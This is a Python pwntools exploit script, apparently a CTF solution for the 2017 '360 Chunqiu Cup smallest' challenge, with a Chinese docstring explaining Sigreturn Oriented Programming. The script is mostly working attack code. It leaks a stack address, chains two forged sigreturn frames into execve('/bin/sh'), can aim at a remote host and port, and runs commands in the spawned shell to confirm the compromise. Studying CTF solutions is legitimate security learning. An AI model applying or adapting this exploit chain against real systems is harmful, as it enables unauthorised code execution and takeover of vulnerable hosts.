#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SROP —— 360 春秋杯 2017 smallest（高级 ROP：Sigreturn Oriented Programming）

赛题条件：
    408 字节、64 位静态链接、stripped、NX、无 PIE、无 RELRO；
    整个程序只有 6 条指令：
        4000b0: xor rax, rax            ; rax = 0 (read)
        4000b3: mov edx, 0x400
        4000b8: mov rsi, rsp            ; 读到栈顶
        4000bb: mov rdi, rax            ; fd = 0
        4000be: syscall
        4000c0: ret
    没有 system、没有 "/bin/sh"、没有任何 libc，甚至没有可写数据段。

核心思想（SROP）：
    Linux 的信号机制会把用户态上下文（全部寄存器）保存在用户栈上的 sigframe 中，
    信号处理函数结束时执行 rt_sigreturn（x86-64 调用号 15），内核按用户栈上的
    sigframe 恢复所有寄存器。攻击者只要控制栈并让 rax=15 后执行 syscall，
    就能一次性控制全部寄存器（rip/rsp/rdi/rsi/rdx/rax...）。

    本题 rax 的值由 read 的返回值控制：发送 N 字节，read 就返回 N。
    因此发送 15 字节即可令 rax=15，进而触发 sigreturn。

利用链（与 CTF-wiki 官方解法一致）：
    1) 发送 3 个 start 地址，让程序反复 read；
    2) 只发 1 字节 0xb3，把当前返回地址改成 start+3（跳过 xor rax,rax），
       此时 read 返回 1 -> rax=1，程序执行 write(1, rsp, 0x400) 泄露栈地址；
    3) 用泄露的栈地址构造 sigframe #1：read(0, stack_addr, 0x400)；
    4) 发送 15 字节触发 sigreturn，内核按 frame #1 再次读取；
    5) 读入 sigframe #2（execve("/bin/sh", 0, 0)）与 "/bin/sh"；
    6) 再发送 15 字节触发 sigreturn，拿到 shell。

注意：每一步都必须等上一步的 read 真正读走数据后再发下一段，
否则两段数据会落进同一个 read 的缓冲区，导致整个帧错位（本脚本用 sleep 对齐）。

运行前提：python3 + pwntools；x86-64。
用法：python3 exp_srop.py
"""
from pathlib import Path
import os
import sys
import time

from pwn import *

HERE = Path(__file__).resolve().parent
BIN = HERE / "smallest"

context.clear(arch="amd64")
context.log_level = os.environ.get("LOG", "info")

START = 0x4000B0       # xor rax, rax; mov edx,0x400; mov rsi,rsp; mov rdi,rax; syscall; ret
SYSCALL_RET = 0x4000BE # syscall; ret
STEP = 0.25            # 每个 read 之间的同步等待


def start():
    if args.REMOTE:
        return remote(args.HOST or "127.0.0.1", int(args.PORT or 9999))
    return process(str(BIN), cwd=str(HERE))


def get_shell(io):
    time.sleep(1.0)
    if args.INTERACTIVE:
        io.interactive()
        return
    cmd = args.CMD or "id; whoami; pwd"
    io.sendline(cmd.encode() + b"; echo __PWNED__; exit")
    # 看到标记就立即停止接收，避免目标继续阻塞（有些题拿 shell 后主程序还在 read）
    out = b""
    while True:
        try:
            chunk = io.recv(timeout=3)
        except EOFError:
            break
        if not chunk:
            break
        out += chunk
        if b"__PWNED__" in out:
            break
    sys.stdout.write(out.decode(errors="replace"))
    if b"__PWNED__" not in out:
        log.failure("未拿到 shell（未观察到 __PWNED__ 标记）")
        sys.exit(1)
    log.success("成功拿到 shell，命令回显如上")


def main():
    io = start()

    # ---- 1. 先铺 3 个 start 地址，制造连续三次 read ----
    io.send(p64(START) * 3)
    time.sleep(STEP)

    # ---- 2. 只发 1 字节 0xb3：read 返回 1 -> rax=1，且把返回地址改成 start+3 ----
    io.send(b"\xb3")

    # 此时执行 write(1, rsp, 0x400)，把栈上的内容打回来
    leak = io.recvn(0x400)
    stack_addr = u64(leak[8:16])
    log.success(f"泄露栈地址 stack_addr = {hex(stack_addr)}")
    if stack_addr < 0x7F0000000000 or stack_addr > 0x7FFFFFFFFFFF:
        log.warning("泄露值不像栈地址，请检查环境（ASLR/argv 布局）")
    time.sleep(STEP)

    # ---- 3. sigframe #1：read(0, stack_addr, 0x400)，并把 rsp 切到 stack_addr ----
    frame1 = SigreturnFrame()
    frame1.rax = constants.SYS_read
    frame1.rdi = 0
    frame1.rsi = stack_addr
    frame1.rdx = 0x400
    frame1.rsp = stack_addr
    frame1.rip = SYSCALL_RET

    io.send(p64(START) + b"a" * 8 + bytes(frame1))
    time.sleep(STEP)

    # ---- 4. 发送 15 字节：read 返回 15 -> rax=15 -> sigreturn ----
    io.send(p64(SYSCALL_RET) + b"b" * 7)
    time.sleep(STEP)

    # ---- 5. sigframe #2：execve("/bin/sh", 0, 0)，"/bin/sh" 紧跟在 frame 之后 ----
    frame2 = SigreturnFrame()
    frame2.rax = constants.SYS_execve
    str_off = 16 + len(bytes(frame2))          # p64(START) + 8 字节填充之后
    frame2.rdi = stack_addr + str_off
    frame2.rsi = 0
    frame2.rdx = 0
    frame2.rsp = stack_addr
    frame2.rip = SYSCALL_RET

    payload3 = p64(START) + b"c" * 8 + bytes(frame2) + b"/bin/sh\x00"
    io.send(payload3)
    time.sleep(STEP)

    # ---- 6. 再发 15 字节触发第二次 sigreturn -> execve ----
    io.send(p64(SYSCALL_RET) + b"c" * 7)
    get_shell(io)


if __name__ == "__main__":
    main()
